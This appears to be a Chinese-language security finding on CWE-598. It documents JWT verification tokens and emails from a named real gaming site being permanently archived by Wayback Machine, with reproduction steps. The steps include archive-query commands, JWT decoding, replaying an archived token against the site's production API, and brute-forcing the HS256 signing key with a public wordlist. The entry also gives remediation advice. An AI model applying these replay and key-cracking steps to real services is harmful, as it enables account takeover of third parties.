# CWE-598：邮件链接敏感值（验证 JWT / 用户邮箱）置于 GET query，被 Wayback Machine 公开存档永久泄露 —— 含利用验证（finding 210）

## 原理
前端把邮箱验证 token 与找回密码邮箱拼进 GET URL（`/verify-email?token=<JWT>`、`/forgot-password?email=<email>`）。邮件客户端的链接预览爬虫会在收信后**秒级**抓取该 URL，第三方公开存档（web.archive.org）随之完整收录——敏感值从此永久公开可读，即使 JWT 早已过期。CWE-598（Use of GET Request Method With Sensitive Query Strings）。

实例（peakplay.com，2025-06 归档）：
- `https://peakplay.com/verify-email?token=eyJhbGciOiJIUzI1NiIs...`（HS256 JWT，claims 含真实玩家 email / playerId / firebaseId，TTL 3600s）
- `https://peakplay.com/forgot-password?email=D***93@gmail.com`（2 条快照）

## 前置条件
- 无需任何凭据，仅需访问 web.archive.org 公开 CDX API。
- 想确认"仍未修复"，需要能匿名下载目标前端 SPA bundle（`/assets/index-*.js`）。
- 利用验证需目标生产 API 基址（本目标经前端 `/config.json` 泄露面确认为 `https://api.production.rubyscion.tech/`，Fastify；请求**必须带浏览器 UA，否则 403**）。

## 复现步骤（泄露验证，finding 208）

### ① 全量拉取目标域名归档索引（关键：不要带 collapse=urlkey，否则同 URL 会折叠漏报）
```bash
curl -s "https://web.archive.org/cdx/search/cdx?url=<TARGET_DOMAIN>&matchType=domain&output=json&fl=timestamp,original,statuscode,mimetype,digest&limit=20000"
```
判据：返回 JSON 行数组（peakplay.com 实测 344 条捕获）。

### ② 过滤验证/找回密码类邮件链接（主判据）
```bash
curl -s "https://web.archive.org/cdx/search/cdx?url=<TARGET_DOMAIN>&matchType=domain&output=json&fl=timestamp,original,statuscode,mimetype,digest&filter=original:.*(verify-email|forgot-password).*&limit=20000"
```
判据：出现 `verify-email?token=...` 或 `forgot-password?email=...` 的历史快照即泄露成立。peakplay.com 实测精确 3 条（1 个 verify token + 2 条同邮箱 forgot-password）。先用 ① 的无折叠全量核对总数，防止 ② 的折叠假象。

### ③ 匿名读取原始快照，确认泄露载体是 URL 本身而非页面正文
```bash
curl -s "https://web.archive.org/web/<TIMESTAMP>id_/<ORIGINAL_URL>"
```
判据：HTTP 200，响应体通常只是 SPA 外壳（`<div id="root">` + `/assets/index-*.js` 引用，peakplay 实例 953B）——PII 在归档记录的 URL query 里。注意 `id_` 后缀是取原始未渲染快照的标识。

### ④ 解码 JWT 确认泄露的身份三元组
```bash
python3 - <<'EOF'
import base64, json
tok = "eyJhbGciOiJIUzI1NiIs..."   # 从 CDX 的 original 列取完整 token
p = tok.split('.')[1]
p += '=' * (-len(p) % 4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(p)), indent=2))
EOF
```
判据：payload 含 `playerId` / `email` / `firebaseId`（或等价身份字段）。同时记录 `iat`/`exp` 与归档时间差：peakplay 实例归档仅晚 `iat` **13 秒**（证明链接预览爬虫即时抓取），且 `exp`（TTL 3600s）过期后快照仍永久公开。

### ⑤ 确认当前前端仍从 query 读取（证明漏洞未修复、后续还会复发）
```bash
curl -s https://<FRONTEND_HOST>/assets/index-<hash>.js | grep -o "currentRoute.value.query"
```
判据：bundle 中 VerifyEmailView 从 query 取 token（压缩后形如 `const{token:n}=wa.currentRoute.value.query;...await f3e(n.toString())`，f3e 即 POST `player/account/register/verify-email {token}`），ForgotPasswordView 从 query 取 email（`typeof n.currentRoute.value.query.email=="string"&&(t.value=...)`）。成立 ⇒ 每次发信链接都可能再次被秒级存档，新 token 存在被第三方抢先使用（邮箱验证/账号流程劫持）的风险。

## 利用验证：归档 token 能否转化为权限/会话（finding 210，2026-11-05 实测 —— 四条路线全部证否）

### ⑥ 归档 JWT 提交生产验证接口（测 token 活性）
```http
POST /player/account/register/verify-email HTTP/2
Host: api.production.rubyscion.tech
Content-Type: application/json
Origin: https://play.peakplay.com

{"token":"<归档 JWT 原值，复现时从 CDX/原始快照现取>"}
```
判据：`400 {"message":"Malformed request","code":"BAD_REQUEST"}` ⇒ 过期 token 已被服务端正确拒绝，归档 token 无残留价值（本目标实测：token 过期 16+ 个月仍被拒）。若返回 2xx 或业务成功 ⇒ token 仍活，直接劫持邮箱验证流程。

### ⑦ 三组对照判定「状态 oracle」（决定能否深挖的关键判据）
| 组 | token | 响应 |
|---|---|---|
| A | 归档原版（真签名，已过期） | 400 Malformed request |
| B | 同 payload，签名段替换为伪造值 | 400 Malformed request（与 A 完全一致） |
| C | 空 body `{}` | 400 Malformed request（与 A/B 完全一致） |

三组一致 ⇒ 统一错误响应，**无差异化 oracle**（无法区分过期/伪造/已验证），不能据此枚举 token 状态。任一组响应出现差异（状态码/消息/长度）⇒ oracle 成立，可进一步枚举利用。

### ⑧ HS256 弱密钥本地破解（伪造新 token 的账号接管路线）
纯本地 HMAC-SHA256 比对（零目标侧流量）：`hmac.new(secret, header.payload, sha256).digest()` → base64url 与签名段比对。候选两路：
1. 品牌定制：域名分段（如目标品牌词/母公司词/产品词）× 大小写 × 后缀组合（!、123、年份等）+ 经典 JWT dev 默认值（secret / your-256-bit-secret / keyboard cat …），共 632 个；
2. wallarm/jwt-secrets `jwt.secrets.list` 全量 103,980 条（python3 多进程 0.1s 跑完）。
本目标 104,612 候选全部未命中 ⇒ 签名密钥非弱密钥，已知 playerId 无法伪造 exp 在未来的合法 token，伪造路线证否。（可配合 kb 条目「JWT HS256 秘密密钥组合爆破器」的 crack/forge 模式。）

### ⑨ 旁路证否
- `firebaseId` 是 Firebase Auth UID，无密码/idToken 不能登录，泄露本身不构成接管原语。
- forgot-password 重置邮件发往受害者邮箱，攻击者不可截获；对真实第三方邮箱主动触发重置超出授权边界，勿执行。

## 利用结论（本目标）与证伪条件
**无即时可利用面**：归档 JWT 已过期被拒、签名密钥非弱密钥、泄露的身份标识单独不构成接管原语——不能转化为权限/数据/会话。成立的是持续性流程缺陷（前端仍从 query 读 token/email，每封验证/重置邮件都会被链接预览爬虫秒级存档）+「1 小时 TTL 竞速窗口」的条件性时序风险。
**证伪条件**：未来归档出现新 verify-email token 且在 TTL 内提交时服务器返回非 400；或签名密钥命中更大字典（rockyou 级）。任一发生 ⇒ 本结论失效，漏洞升级为邮箱验证劫持/账号接管。

## 失败时常见原因
- CDX 查询加了 `collapse=urlkey` → 同 URL 只留一条，低估条数；去掉 collapse 做无折叠全量。
- SPA 部署在子域（如 play.<domain>），邮件链接落在主域 → `matchType=domain` 可覆盖全子域，但⑤的 bundle 要到实际托管 host 上取（必要时 `curl --resolve` 绕 fake-ip/DNS 污染）。
- 过滤正则太窄（只搜 `verify`）漏掉 `forgot-password` / `reset-password` / `activate` 等变体；建议 `.*(verify|forgot|reset|activate).*(email|password|token).*` 多试几组。
- token 已过期 ≠ 无影响：归档 URL 永久公开，且它证明的是**发送机制**会秒级泄密——新签发的 token 同样会被第三方抢先拿到。
- 归档 token 提交一律 400 Malformed request：最常见原因是 token 已过期（TTL 通常 1h，爬虫秒级存档，竞速窗口极窄）。先跑⑦三组对照：三组一致 = 过期被拒、收手；有差异 = oracle 成立再深挖。
- POST 验证接口 403：生产 API 基址要从前端 `/config.json` 确认，且必须带浏览器 UA（默认 curl UA 会被 WAF/网关拦）。
- 弱密钥字典不命中：可能密钥高熵；rockyou 级以上字典再试一轮，仍不中就放弃伪造、转⑦判 oracle。

## 修复建议
改用一次性短时效 token 经 POST body 提交或放在 Referer 不会被外发的路径；邮件正文链接指向无敏感参数的中转页；对邮件链接禁用预览抓取（如加 `X-Frame-Options`/no-preview 头无用于爬虫，根治是参数不放 URL）。另：轮换 JWT 签名密钥（历史签名样本已永久公开）；验证接口保持统一 400 错误响应（当前实现正确，勿改为差异化错误信息）；对已泄露玩家告知并审查账号异常活动。